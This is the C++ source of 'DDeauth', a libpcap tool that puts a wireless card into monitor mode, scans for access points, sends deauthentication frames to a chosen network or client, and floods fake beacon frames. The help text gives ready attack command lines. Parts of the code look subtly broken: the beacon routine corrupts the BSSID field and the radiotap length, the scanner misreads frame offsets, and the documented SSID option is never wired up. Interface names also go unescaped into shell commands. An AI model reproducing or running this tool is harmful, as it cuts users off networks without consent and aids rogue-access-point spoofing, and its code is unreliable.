#include <iostream>
#include <string>
#include <cstring>
#include <cstdlib>
#include <vector>
#include <map>
#include <set>
#include <iomanip>
#include <unistd.h>
#include <getopt.h>
#include <pcap.h>
#include <signal.h>
#include <sys/socket.h>
#include <net/if.h>
#include <sys/ioctl.h>
#include <linux/wireless.h>
#include <arpa/inet.h>

volatile sig_atomic_t running = 1;

void signal_handler(int) {
    running = 0;
}

bool run_command(const std::string& cmd) {
    return (system(cmd.c_str()) == 0);
}

bool set_monitor_mode(const std::string& iface) {
    run_command("ip link set " + iface + " down");
    bool ok = run_command("iw dev " + iface + " set type monitor");
    run_command("ip link set " + iface + " up");
    return ok;
}

bool set_managed_mode(const std::string& iface) {
    run_command("ip link set " + iface + " down");
    bool ok = run_command("iw dev " + iface + " set type managed");
    run_command("ip link set " + iface + " up");
    return ok;
}

bool set_channel(const std::string& iface, int ch) {
    return run_command("iw dev " + iface + " set channel " + std::to_string(ch));
}

void list_interfaces() {
    FILE* fp = popen("iw dev 2>/dev/null", "r");
    if (!fp) {
        std::cerr << "Failed to list interfaces\n";
        return;
    }
    char buf[256];
    while (fgets(buf, sizeof(buf), fp)) {
        std::cout << buf;
    }
    pclose(fp);
}

bool mac_valid(const std::string& mac, uint8_t out[6]) {
    int values[6];
    if (sscanf(mac.c_str(), "%x:%x:%x:%x:%x:%x",
               &values[0], &values[1], &values[2],
               &values[3], &values[4], &values[5]) == 6) {
        for (int i = 0; i < 6; ++i) out[i] = (uint8_t)values[i];
        return true;
    }
    return false;
}

void send_deauth(pcap_t* handle, const std::string& bssid_str, const std::string& station_str, int count) {
    uint8_t bssid[6], station[6];
    if (!mac_valid(bssid_str, bssid)) {
        std::cerr << "Invalid BSSID\n";
        return;
    }
    bool has_station = !station_str.empty();
    if (has_station && !mac_valid(station_str, station)) {
        std::cerr << "Invalid station MAC\n";
        return;
    }

    uint8_t broadcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    uint8_t* dst = has_station ? station : broadcast;

    uint8_t packet[34];
    memset(packet, 0, sizeof(packet));
    packet[0] = 0x00; 
    packet[1] = 0x00; 
    packet[2] = 0x08; 
    packet[3] = 0x00; 
    packet[8] = 0xC0; 
    packet[9] = 0x00; 
    packet[10] = 0x00; 
    packet[11] = 0x00; 
    memcpy(packet+12, dst, 6);
    memcpy(packet+18, bssid, 6);
    memcpy(packet+24, bssid, 6);
    packet[32] = 0x07; 
    packet[33] = 0x00; 

    for (int i = 0; i < count && running; ++i) {
        if (pcap_inject(handle, packet, sizeof(packet)) < 0) {
            std::cerr << "Injection failed: " << pcap_geterr(handle) << "\n";
            break;
        }
        usleep(200000);
    }
}

struct APInfo {
    std::string bssid;
    std::string ssid;
    int channel;
    int signal;
};

void scan_networks(const std::string& iface, int duration) {
    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* handle = pcap_open_live(iface.c_str(), 65536, 0, 500, errbuf);
    if (!handle) {
        std::cerr << "pcap_open_live: " << errbuf << "\n";
        return;
    }

    std::map<std::string, APInfo> aps;

    struct pcap_pkthdr* header;
    const u_char* packet;
    time_t start = time(nullptr);
    while (time(nullptr) - start < duration && running) {
        int ret = pcap_next_ex(handle, &header, &packet);
        if (ret <= 0) continue;
        if (header->len < 24) continue;
        uint8_t type = packet[0] & 0x0C;
        uint8_t subtype = (packet[0] & 0xF0) >> 4;
        if (type == 0x00 && subtype == 8) {
            uint8_t mac[6];
            memcpy(mac, packet+10, 6);
            char bssid_str[18];
            snprintf(bssid_str, sizeof(bssid_str), "%02x:%02x:%02x:%02x:%02x:%02x",
                     mac[0],mac[1],mac[2],mac[3],mac[4],mac[5]);
            int offset = 24 + 12;
            std::string ssid;
            int channel = 0;
            int signal_dbm = (int8_t)packet[18];
            while (offset < header->len) {
                uint8_t id = packet[offset];
                uint8_t len = packet[offset+1];
                if (id == 0) {
                    ssid = std::string((const char*)&packet[offset+2], len);
                } else if (id == 3) {
                    channel = packet[offset+2];
                }
                offset += 2 + len;
                if (len == 0) break;
            }
            std::string key(bssid_str);
            if (aps.find(key) == aps.end() || aps[key].signal < signal_dbm) {
                aps[key] = {bssid_str, ssid, channel, signal_dbm};
            }
        }
    }
    pcap_close(handle);

    std::cout << std::left << std::setw(20) << "BSSID"
              << std::setw(30) << "SSID"
              << std::setw(8) << "CH"
              << "SIGNAL\n";
    for (const auto& p : aps) {
        std::cout << std::setw(20) << p.second.bssid
                  << std::setw(30) << (p.second.ssid.empty() ? "<hidden>" : p.second.ssid)
                  << std::setw(8) << p.second.channel
                  << p.second.signal << " dBm\n";
    }
}

void send_beacon(pcap_t* handle, const std::string& bssid_str, const std::string& ssid, int channel, int count) {
    uint8_t bssid[6];
    if (!mac_valid(bssid_str, bssid)) {
        std::cerr << "Invalid BSSID\n";
        return;
    }
    std::vector<uint8_t> packet(24 + 12 + ssid.length() + 5);
    memset(packet.data(), 0, packet.size());
    packet[0] = 0x00; 
    packet[1] = 0x00; 
    packet[2] = 0x08; 
    packet[3] = 0x00; 
    packet[8] = 0x80; 
    packet[9] = 0x00; 
    memset(&packet[12], 0xff, 6);
    memcpy(&packet[18], bssid, 6);
    memcpy(&packet[24], bssid, 6);
    packet[24+0] = 0x00; 
    packet[24+1] = 0x00; 
    size_t pos = 24+8;
    packet[pos++] = 0x00;
    packet[pos++] = ssid.length();
    memcpy(&packet[pos], ssid.data(), ssid.length());
    pos += ssid.length();
    packet[pos++] = 0x03; 
    packet[pos++] = 0x01; 
    packet[pos++] = (uint8_t)channel;
    packet[2] = (pos & 0xFF);
    packet[3] = (pos >> 8);

    for (int i = 0; i < count && running; ++i) {
        if (pcap_inject(handle, packet.data(), pos) < 0) {
            std::cerr << "Beacon inject failed: " << pcap_geterr(handle) << "\n";
            break;
        }
        usleep(102400);
    }
}

void print_help(const char* prog) {
    std::cout << "DDeauth - WiFi deauth & scan tool\n\n"
              << "Usage: " << prog << " --start-<iface> [--deauth] [--check-smc] [--beacon] [options]\n"
              << "       " << prog << " --stop-<iface>\n"
              << "       " << prog << " --list\n\n"
              << "Examples:\n"
              << "  " << prog << " --start-wlan0                                    # set monitor mode\n"
              << "  " << prog << " --start-wlan0 --deauth -m aa:bb:cc:dd:ee:ff -c 6 -t 10\n"
              << "  " << prog << " --start-wlan0 --deauth -s 11:22:33:44:55:66 -m aa:bb:cc:dd:ee:ff -c 6 -t 5\n"
              << "  " << prog << " --start-wlan0 --check-smc -t 10                 # scan for APs\n"
              << "  " << prog << " --start-wlan0 --beacon -s TestAP -m aa:bb:cc:dd:ee:ff -c 6 -t 100\n"
              << "  " << prog << " --stop-wlan0\n\n"
              << "Options:\n"
              << "  --start-<iface>   Set interface to monitor mode and use it for operations\n"
              << "  --stop-<iface>    Set interface back to managed mode\n"
              << "  --list            List wireless interfaces\n"
              << "  --deauth          Send deauthentication packets\n"
              << "  --check-smc       Scan for nearby WiFi networks\n"
              << "  --beacon          Flood beacon frames with a custom SSID\n"
              << "  -m <MAC>          Target BSSID (xx:xx:xx:xx:xx:xx)\n"
              << "  -s <MAC>          Station MAC (if omitted, broadcast deauth used)\n"
              << "  -c <channel>      Channel number\n"
              << "  -t <num>          For --deauth/--beacon: number of packets (default 10)\n"
              << "                    For --check-smc: scan duration in seconds (default 5)\n"
              << "  --help            Show this help\n"
              << "  --version         Show version\n";
}

int main(int argc, char* argv[]) {
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);

    std::string iface;
    bool set_monitor = false;
    bool set_stop = false;

    std::vector<char*> new_argv;
    new_argv.push_back(argv[0]);
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg.rfind("--start-", 0) == 0) {
            iface = arg.substr(8);
            set_monitor = true;
        } else if (arg.rfind("--stop-", 0) == 0) {
            iface = arg.substr(7);
            set_stop = true;
        } else {
            new_argv.push_back(argv[i]);
        }
    }
    int new_argc = new_argv.size();
    char** new_argv_ptr = new_argv.data();

    if (set_stop) {
        if (iface.empty()) {
            std::cerr << "No interface specified for --stop\n";
            return 1;
        }
        if (!set_managed_mode(iface)) {
            std::cerr << "Failed to set managed mode on " << iface << "\n";
        } else {
            std::cout << iface << " set to managed mode\n";
        }
        return 0;
    }

    if (new_argc == 1 && set_monitor) {
        if (!set_monitor_mode(iface)) {
            std::cerr << "Failed to set monitor mode on " << iface << "\n";
            return 1;
        }
        std::cout << iface << " set to monitor mode\n";
        return 0;
    }

    static int count = 10;
    static int channel = 0;
    static std::string bssid, station, ssid;

    enum { MODE_NONE, MODE_DEAUTH, MODE_SCAN, MODE_BEACON } mode = MODE_NONE;

    static struct option long_opts[] = {
        {"deauth",    no_argument, 0, 'D'},
        {"check-smc", no_argument, 0, 'S'},
        {"beacon",    no_argument, 0, 'B'},
        {"list",      no_argument, 0, 'l'},
        {"help",      no_argument, 0, 'h'},
        {"version",   no_argument, 0, 'v'},
        {0,0,0,0}
    };

    int opt;
    while ((opt = getopt_long(new_argc, new_argv_ptr, "t:s:m:c:hv", long_opts, nullptr)) != -1) {
        switch (opt) {
            case 'D': mode = MODE_DEAUTH; break;
            case 'S': mode = MODE_SCAN; break;
            case 'B': mode = MODE_BEACON; break;
            case 'l': list_interfaces(); return 0;
            case 't': count = std::stoi(optarg); break;
            case 's': station = optarg; break;
            case 'm': bssid = optarg; break;
            case 'c': channel = std::stoi(optarg); break;
            case 'h': print_help(new_argv[0]); return 0;
            case 'v': std::cout << "DDeauth v1.0\n"; return 0;
            default: print_help(new_argv[0]); return 1;
        }
    }

    if (mode == MODE_NONE) {
        print_help(new_argv[0]);
        return 1;
    }

    if (iface.empty()) {
        std::cerr << "No interface specified. Use --start-<iface>\n";
        return 1;
    }

    if (set_monitor) {
        if (!set_monitor_mode(iface)) {
            std::cerr << "Failed to set monitor mode on " << iface << "\n";
            return 1;
        }
        usleep(500000);
    }

    if (mode == MODE_SCAN) {
        scan_networks(iface, count);
        return 0;
    }

    if (channel == 0) {
        std::cerr << "Channel required (-c)\n";
        return 1;
    }
    if (!set_channel(iface, channel)) {
        std::cerr << "Failed to set channel " << channel << " on " << iface << "\n";
        return 1;
    }

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* handle = pcap_open_live(iface.c_str(), 65536, 1, 500, errbuf);
    if (!handle) {
        std::cerr << "pcap_open_live: " << errbuf << "\n";
        return 1;
    }

    if (mode == MODE_DEAUTH) {
        if (bssid.empty()) {
            std::cerr << "BSSID required (-m)\n";
            pcap_close(handle);
            return 1;
        }
        send_deauth(handle, bssid, station, count);
    } else if (mode == MODE_BEACON) {
        if (bssid.empty()) {
            std::cerr << "BSSID required (-m)\n";
            pcap_close(handle);
            return 1;
        }
        if (ssid.empty()) ssid = "FreeWiFi";
        send_beacon(handle, bssid, ssid, channel, count);
    }

    pcap_close(handle);
    return 0;
}
